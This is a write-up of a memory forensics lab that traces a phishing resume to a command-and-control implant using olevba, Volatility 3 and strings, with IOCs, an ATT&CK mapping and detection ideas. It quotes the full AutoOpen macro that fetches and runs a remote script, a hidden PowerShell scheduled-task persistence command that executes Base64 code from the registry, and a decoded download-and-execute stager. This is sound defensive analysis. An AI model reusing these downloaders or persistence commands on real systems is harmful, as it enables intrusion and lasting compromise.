<div align="center">

# 🧠 MEMORY FORENSICS INVESTIGATION

**`> OPEN THE RESUME. DUMP THE RAM. FIND THE IMPLANT.`**

![type](https://img.shields.io/badge/type-hands--on%20lab-f1c40f?style=for-the-badge&labelColor=000000)
![role](https://img.shields.io/badge/role-incident%20responder-f1c40f?style=for-the-badge&labelColor=000000)
![tools](https://img.shields.io/badge/tools-Volatility%203%20%7C%20olevba%20%7C%20strings-f1c40f?style=for-the-badge&labelColor=000000)
![status](https://img.shields.io/badge/status-pwned-f1c40f?style=for-the-badge&labelColor=000000)

</div>

---

## `$ whoami`

Write-up of an investigation that starts with a **job application email** and ends inside a **memory dump**. Maxine, a human resources specialist at *Quick Logistics LLC*, received a resume for an open position. The attached document was malicious and compromised her workstation, and the security team flagged suspicious commands on it.

Two artefacts are provided:

| File | What it is |
|------|------------|
| `Resume - Application for Junior IT Analyst Role.eml` | the phishing email (104,938 bytes) |
| `WKSTN-2961.raw` | a memory dump of the victim workstation (1,048,485,888 bytes, 1 GB) |

Everything is done in a Linux terminal with `grep`, `python3`, `md5sum`, `olevba` (document macros), **Volatility 3** (memory) and `strings`.

## `$ cat findings.txt`

| Question | Finding |
|----------|---------|
| Sender | `westaylor23@outlook.com` |
| Victim | `maxine.beck@quicklogisticsorg.onmicrosoft.com` |
| Attachment | `Resume_WesleyTaylor.doc`, MD5 `52c4384a0b9e248b95804352ebec6c5b` |
| Stage 2 download (from the macro) | `https://files.boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update.png` |
| Process that ran stage 2 | `wscript.exe`, PID **4260**, parent PID **1124** (`WINWORD.EXE`) |
| Stage 2 payload | `C:\ProgramData\update.js` |
| Binary downloaded by the script | `https://files.boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe` |
| C2 process | `updater.exe`, PID **6216**, `C:\Windows\Tasks\updater.exe` |
| C2 address | **`128.199.95.189:8080`** |
| Attachment in memory | `\Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc` |
| Persistence | scheduled task `Updater`, daily at 09:00, runs PowerShell that executes code stored in the registry |

## 📑 Table of contents

- [🧰 1. The artefacts and the email](#-1-the-artefacts-and-the-email)
- [📎 2. The attachment](#-2-the-attachment)
- [🧬 3. The macro](#-3-the-macro)
- [🌳 4. Process tree](#-4-process-tree)
- [🌐 5. Command lines and connections](#-5-command-lines-and-connections)
- [🔤 6. Strings: the download URL](#-6-strings-the-download-url)
- [🔁 7. Persistence](#-7-persistence)
- [📂 8. The attachment inside the dump](#-8-the-attachment-inside-the-dump)
- [🕒 Timeline](#-timeline)
- [🔍 Useful commands](#-useful-commands)
- [🧾 Indicators of compromise](#-indicators-of-compromise)
- [🧭 MITRE ATT&CK mapping](#-mitre-attck-mapping)
- [💡 Takeaways](#-takeaways)

---

## 🧰 1. The artefacts and the email

```bash
cd /home/ubuntu/Desktop/Artefacts
ls -la
grep -iE "^(from|to|reply-to|return-path|subject):|filename|Content-Type: application" *.eml
```

![Artefacts and email headers](images/01-artefacts-and-email-headers.png)

| Header | Value |
|--------|-------|
| From | `"westaylor23@outlook.com" <westaylor23@outlook.com>` |
| To | `"maxine.beck@quicklogisticsorg.onmicrosoft.com"` |
| Subject | `Resume - Application for Junior IT Analyst Role` |
| Return-Path | `westaylor23@outlook.com` |
| Attachment | `application/msword`, `filename="Resume_WesleyTaylor.doc"`, `size=64000` |

The mail uses a free consumer mailbox, and the subject is a job application sent to a human resources specialist, the person who is expected to open attachments from strangers. A resume as a legacy `.doc` file (which allows macros) is the lure.

---

## 📎 2. The attachment

The attachment is saved from the email with a small script. It is written to a file so the shell does not interfere with it:

```bash
cd /home/ubuntu/Desktop/Artefacts
cat > extract.py <<'EOF'
import email, glob
m = email.message_from_file(open(glob.glob("*.eml")[0]))
for p in m.walk():
    if p.get_filename():
        open(p.get_filename(), "wb").write(p.get_payload(decode=True))
        print("SAVED:", p.get_filename())
EOF
python3 extract.py
md5sum Resume_WesleyTaylor.doc
```

![MD5 of the attachment](images/04-attachment-md5.png)

```
52c4384a0b9e248b95804352ebec6c5b  Resume_WesleyTaylor.doc
```

The MD5 has 32 hexadecimal characters, which is the right length.

---

## 🧬 3. The macro

```bash
olevba Resume_WesleyTaylor.doc | head -60
```

![olevba summary](images/02-olevba-macro-iocs.png)

`olevba` flags the keywords that matter:

| Type | Keyword | Meaning |
|------|---------|---------|
| AutoExec | `AutoOpen` | runs when the document is opened |
| Suspicious | `Microsoft.XMLHTTP` | can download files from the Internet |
| Suspicious | `Adodb.Stream`, `savetofile`, `write` | writes a file to disk |
| Suspicious | `WScript.Shell`, `Shell`, `Exec` | runs a program |
| IOC | the URL below, `update.js`, `wscript.exe` | what it fetches, saves and runs |

The full source of the macro (module `NewMacros.bas`; `ThisDocument` is empty):

```bash
olevba Resume_WesleyTaylor.doc
```

![Macro source](images/03-vba-macro-source.png)

```vb
Sub AutoOpen()
spath = "C:\ProgramData\"
Dim xHttp: Set xHttp = CreateObject("Microsoft.XMLHTTP")
Dim bStrm: Set bStrm = CreateObject("Adodb.Stream")
xHttp.Open "GET", "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png", False
xHttp.Send
With bStrm
    .Type = 1
    .Open
    .write xHttp.responseBody
    .savetofile spath & "\update.js", 2
End With
Set shell_object = CreateObject("WScript.Shell")
shell_object.Exec ("wscript.exe C:\ProgramData\update.js")
End Sub
```

| Line | Effect |
|------|--------|
| `AutoOpen` | starts the moment the document opens |
| `xHttp.Open "GET", ".../update.png"` | downloads a file named like an image |
| `.savetofile spath & "\update.js", 2` | saves it as **`C:\ProgramData\update.js`** |
| `shell_object.Exec ("wscript.exe C:\ProgramData\update.js")` | runs it with Windows Script Host |

The `.png` name is a disguise: the content is saved as a JavaScript file and executed. The URL joins the four lines of the `olevba` summary table, which wraps long values, and is confirmed by the macro source above.

---

## 🌳 4. Process tree

Volatility 3 is slow on a 1 GB image, so each plugin is run once and its output saved to a file that can be searched afterwards:

```bash
vol -f WKSTN-2961.raw windows.pstree > pstree.txt 2>/dev/null
wc -l pstree.txt
grep -a -iE "wscript|update.js|WINWORD" pstree.txt
```

![WINWORD and wscript in the process tree](images/05-pstree-word-wscript.png)

93 lines in total. The matching ones:

| Depth | PID | PPID | Process | Created (UTC) |
|-------|-----|------|---------|---------------|
| `****` | **1124** | 1440 | `WINWORD.EXE` | 2023-08-21 14:12:31 |
| `*****` | 4336 | 1124 | `WINWORD.EXE` | 14:12:34 (exited 14:12:45) |
| `*****` | **4260** | **1124** | **`wscript.exe`** | **14:12:47** |

`wscript.exe` is a **child of `WINWORD.EXE`** (PID 1124), exactly as the macro predicts. A second `WINWORD.EXE` (PID 4336) under the first exits after 11 seconds. Its purpose is not shown by this output and it is not needed for the answers.

The children of `wscript.exe`:

```bash
grep -a -A6 "wscript.exe" pstree.txt
```

![Children of wscript.exe](images/06-wscript-children-updater-exe.png)

| Depth | PID | PPID | Process | Created (UTC) |
|-------|-----|------|---------|---------------|
| `*****` | 4260 | 1124 | `wscript.exe` | 14:12:47 |
| `******` | **6216** | 4260 | **`updater.exe`** | **14:12:48** |
| `*******` | 4464 | 6216 | `conhost.exe` | 14:14:03 |

`updater.exe` is created **one second** after `wscript.exe` starts `update.js`, and its parent is `wscript.exe`. The name looks like an update helper.

The same view also lists `DumpIt.exe` (PID 6332, child of `cmd.exe` 6932, created 14:14:25). That is the name of a well known memory acquisition tool, and the time matches the end of the capture, so it is most likely the tool that took the dump (identified by name, not verified further).

---

## 🌐 5. Command lines and connections

```bash
vol -f WKSTN-2961.raw windows.cmdline > cmdline.txt 2>/dev/null &
vol -f WKSTN-2961.raw windows.netscan > netscan.txt 2>/dev/null &

grep -a -E "^(4260|6216)\b" cmdline.txt
grep -a -E "updater|6216" netscan.txt | head
```

![cmdline and netscan](images/08-cmdline-netscan-updater-exe.png)

| Plugin | Result |
|--------|--------|
| `cmdline`, PID 4260 | `wscript.exe C:\ProgramData\update.js` |
| `cmdline`, PID 6216 | `"C:\Windows\Tasks\updater.exe"` |
| `netscan`, PID 6216 | TCP `10.10.49.181:63xxx` to **`128.199.95.189:8080`**, state `CLOSED`, between 14:14:13 and 14:16:11 |

`updater.exe` (PID 6216) is the only process in that output with connections to an external address, so it is the process that established the **C2** channel, to **`128.199.95.189:8080`**. Its path, `C:\Windows\Tasks\updater.exe`, is a folder that is writable by users and that is rarely reviewed. The connections are `CLOSED` because the dump was taken after they ended.

A limit of `cmdline`: it only lists processes that were running when the dump was taken, so short lived commands do not appear. That is why the scheduled task command (section 7) is not found there.

---

## 🔤 6. Strings: the download URL

`update.js` is a script, so its source is still in memory as plain text. The first search in ASCII found nothing useful, and the second, in **UTF-16** (`-el`, 16-bit little endian, the encoding Windows uses internally), found it:

```bash
strings -a WKSTN-2961.raw | grep -a -i "boogeymanisback" | sort -u | head -15
strings -a -el WKSTN-2961.raw | grep -a -i "boogeymanisback" | sort -u | head -15
```

![Attacker URLs in memory](images/07-strings-attacker-urls-ascii-and-utf16.png)

Among the results:

```
https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png
var url = "https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe"
```

The second line looks like code from `update.js` itself: the script holds the address of **`update.exe`** in a variable, downloads it, and runs it. In memory the resulting process is `updater.exe` from `C:\Windows\Tasks\`. The step of the script that saves it under that name was not recovered, so the link between `update.exe` and `updater.exe` is deduced from the timing (created one second after `wscript.exe`) and the matching URL.

A first search for `https?://...updater` only returned Microsoft Teams and Skype URLs containing `UpdateRing`. It matched the word and not the attacker. Searching for the attacker's domain was the fix.

---

## 🔁 7. Persistence

The scheduled task is found by searching the whole dump for `schtasks`. A broad search is full of the program's own help text (`/Create /?`, `/Delete /?`), so it is narrowed to lines that also mention `updater`:

```bash
strings -a WKSTN-2961.raw    | grep -a -iE "schtasks.*updater|/tn .*updater|Tasks.updater\.exe" | sort -u | head -10
strings -a -el WKSTN-2961.raw | grep -a -iE "schtasks.*updater|/tn .*updater|Tasks.updater\.exe" | sort -u | head -10
```

Two forms of the same command appear. As the attacker typed it (ASCII):

```
schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))\"'
```

And as the process command line (UTF-16):

```
"C:\Windows\system32\schtasks.exe" /Create /F /SC DAILY /ST 09:00 /TN Updater /TR "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))\""
```

| Part | Meaning |
|------|---------|
| `/SC DAILY /ST 09:00` | every day at 09:00 |
| `/TN Updater` | task name, chosen to look like a normal updater |
| `/F` | overwrite if it exists |
| `powershell.exe -NonI -W hidden` | PowerShell with no interaction and no window |
| `gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug` | read the registry value `debug` |
| `FromBase64String(...)` then `IEX` | decode it and execute it |

So the implant's code is **stored in the registry** (`HKCU:\Software\Microsoft\Windows\CurrentVersion`, value `debug`) and a scheduled task runs it every day. No script file is left on disk. The attacker's own output was also left in memory:

> Schtasks persistence established using listener http stored in HKCU:\Software\Microsoft\Windows\CurrentVersion\debug with Updater daily trigger at 09:00.

A Base64 fragment of the stager shows up in the same search. It begins in the middle of a block, so two filler characters are added in front to align it before decoding (UTF-16LE):

```python
import base64
s = 'BkAGUAcgBzAC4AQQBkAGQAKAAiAEMAbwBvAGsAaQBlACIALAAiAGgAbABGAEsAcwBBAE8AagA9AFkAYgBNAEwANwAxAGsAUgBtAEsAZQBBADUAMAAzAE0AOABWAGoAcwA4AFcAOABXADQAZgBZAD0AIgApADsAJABkAGEAdABhAD0AJAB3AGMALgBEAG8AdwBuAGwAbwBhAGQARABhAHQAYQAoACQAcwBlAHIAKwAkAHQAKQA7ACQAaQB2AD0AJABkAGEAdABhAFsAMAAuAC4AMwBdADsAJABkAGEAdABhAD0AJABkAGEAdABhAFsANAAuAC4AJABkAGEAdABhAC4AbABlAG4AZwB0AGgAXQA7AC0AagBvAGkAbgBbAEMAaABhAHIAWwBdAF0AKAAmACAAJABSACAAJABkAGEAdABhACAAKAAkAEkAVgArACQASwApACkAfABJAEUAWAA='
s = 'AA' + s
s += '=' * (-len(s) % 4)
print(base64.b64decode(s).decode('utf-16le', errors='ignore'))
```

```
ders.Add("Cookie","hlFKsAOj=YbML71kRmKeA503M8Vjs8W8W4fY=");$data=$wc.DownloadData($ser+$t);$iv=$data[0..3];$data=$data[4..$data.length];-join[Char[]](& $R $data ($IV+$K))|IEX
```

The stager adds a cookie header, downloads data from the server, takes the first four bytes as an initialization vector, decrypts the rest with a key, and runs the result with `IEX`: an encrypted second stage fetched over HTTP.

---

## 📂 8. The attachment inside the dump

```bash
vol -f WKSTN-2961.raw windows.filescan > filescan.txt 2>/dev/null &
grep -a -i "Resume_WesleyTaylor" filescan.txt
```

```
0xe58f86465740  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc  216
0xe58f878c1420  \Users\maxine.beck\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\WQHGZCFI\Resume_WesleyTaylor (002).doc  216
```

Two file objects with the same path. The folder `Content.Outlook` is where Outlook keeps a temporary copy of an attachment when it is opened, and `(002)` in the name is added when a file with the same name already exists there. `filescan` prints the path without the drive letter, so the full Windows path starts with `C:`.

---

## 🕒 Timeline

Times from Volatility (UTC, 2023-08-21).

| Time | Event |
|------|-------|
| 14:12:31 | `WINWORD.EXE` (PID 1124) starts with the attachment |
| 14:12:34 | a second `WINWORD.EXE` (PID 4336) starts and exits at 14:12:45 |
| 14:12:47 | the macro runs `wscript.exe` (PID 4260) on `C:\ProgramData\update.js` |
| 14:12:48 | `updater.exe` (PID 6216) starts from `C:\Windows\Tasks\` |
| 14:14:03 | `conhost.exe` (PID 4464) under `updater.exe` |
| 14:14:13 to 14:16:11 | connections from `updater.exe` to `128.199.95.189:8080` |
| 14:14:25 | `DumpIt.exe` starts, the memory acquisition |

The scheduled task is not timestamped in the output, so it is not placed on this timeline.

---

## 🔍 Useful commands

| Goal | Command |
|------|---------|
| Mail headers | `grep -iE "^(from\|to\|reply-to\|return-path\|subject):\|filename\|Content-Type: application" *.eml` |
| Extract an attachment | `python3 extract.py` (script in section 2) |
| Hash of a file | `md5sum file` |
| Macros in a document | `olevba file.doc` |
| Process tree | `vol -f dump.raw windows.pstree > pstree.txt` |
| Command lines | `vol -f dump.raw windows.cmdline > cmdline.txt` |
| Network connections | `vol -f dump.raw windows.netscan > netscan.txt` |
| Files in memory | `vol -f dump.raw windows.filescan > filescan.txt` |
| Text in memory, ASCII | `strings -a dump.raw \| grep -a -i "<word>"` |
| Text in memory, UTF-16 | `strings -a -el dump.raw \| grep -a -i "<word>"` |

---

## 🧾 Indicators of compromise

| Type | Value | Context |
|------|-------|---------|
| Email | `westaylor23@outlook.com` | sender |
| File | `Resume_WesleyTaylor.doc` | MD5 `52c4384a0b9e248b95804352ebec6c5b` |
| Domain | `files.boogeymanisback[.]lol` | payload hosting |
| URL | `https://files.boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update.png` | stage 2, saved as `update.js` |
| URL | `https://files.boogeymanisback[.]lol/aa2a9c53cbb80416d3b47d85538d9971/update.exe` | binary downloaded by the script |
| File | `C:\ProgramData\update.js` | stage 2 payload |
| File | `C:\Windows\Tasks\updater.exe` | implant (PID 6216) |
| IP:port | `128.199.95.189:8080` | C2 |
| Scheduled task | `Updater` | daily 09:00, runs code from the registry |
| Registry | `HKCU:\Software\Microsoft\Windows\CurrentVersion`, value `debug` | stored second stage |
| Process chain | `WINWORD.EXE` to `wscript.exe` to `updater.exe` | execution |
| Host / user | `WKSTN-2961` / `maxine.beck` | affected |

## 🧭 MITRE ATT&CK mapping

| Tactic | Technique |
|--------|-----------|
| Initial Access | T1566.001 Phishing: Spearphishing Attachment |
| Execution | T1204.002 User Execution: Malicious File |
| Execution | T1059.005 Visual Basic (macro), T1059.007 JavaScript (`update.js`) |
| Defense Evasion | T1218 System Binary Proxy Execution (`wscript.exe`) |
| Defense Evasion | T1036 Masquerading (`update.png`, `updater.exe`, task name `Updater`) |
| Defense Evasion | T1112 Modify Registry (code stored in `debug`) |
| Persistence | T1053.005 Scheduled Task |
| Command and Control | T1105 Ingress Tool Transfer |
| Command and Control | T1071.001 Web Protocols (HTTP, port 8080) |

## 💡 Takeaways

- **Start from the document.** `olevba` shows the whole chain in a few lines: what opens it, what it downloads, where it saves, and what it runs.
- **Parent and child tell the story.** Word starting `wscript.exe`, which starts an executable from `C:\Windows\Tasks\`, is an unmistakable chain.
- **Run slow memory plugins once.** Saving `pstree`, `cmdline`, `netscan` and `filescan` to files turns later questions into quick `grep` searches.
- **Know what a plugin cannot see.** `cmdline` only lists running processes, so a short lived `schtasks` command had to be found with `strings`.
- **Search both text encodings.** The URL was only found in UTF-16 (`strings -el`), and Windows keeps much text that way.
- **Narrow a noisy search with a second term.** `schtasks` alone returned help text. Adding the name `updater` isolated the real command.
- **A word match is not an indicator.** The word `Updater` matched Teams and Skype configuration URLs.
- **Fileless persistence is possible.** The scheduled task reads its code from a registry value, so no script file exists to find on disk.
- **Detection ideas:** alert on Office applications starting `wscript.exe` or `cscript.exe`, on executables created under `C:\Windows\Tasks\`, on `schtasks /Create` that runs PowerShell with `-W hidden` and `FromBase64String`, and on registry values under `CurrentVersion` that contain long Base64 data.

---

<div align="center">

`exploitcartel` ⚡ `open-the-resume-dump-the-ram`

</div>
